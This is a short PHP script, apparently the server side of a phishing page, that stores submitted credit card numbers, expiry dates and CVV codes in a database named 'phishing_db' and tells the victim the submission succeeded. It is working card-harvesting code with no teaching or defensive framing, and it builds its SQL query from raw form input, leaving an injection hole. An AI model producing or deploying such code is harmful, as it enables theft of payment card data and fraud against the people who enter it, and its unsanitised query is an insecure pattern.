<?php
// Connect to MySQL database using XAMPP's default settings
$conn = new mysqli("localhost", "root", "", "phishing_db");

// Check connection
if ($conn->connect_error) {
  die("Connection failed: " . $conn->connect_error);
}

// Get form data
$card_number = $_POST['card_number'];
$expiry = $_POST['expiry'];
$cvv = $_POST['cvv'];

// Insert data into database
$sql = "INSERT INTO cards (card_number, expiry, cvv) VALUES ('$card_number', '$expiry', '$cvv')";

if ($conn->query($sql) === TRUE) {
  echo "Card information submitted successfully!";
} else {
  echo "Error: " . $sql . "
" . $conn->error;
}

$conn->close();
?>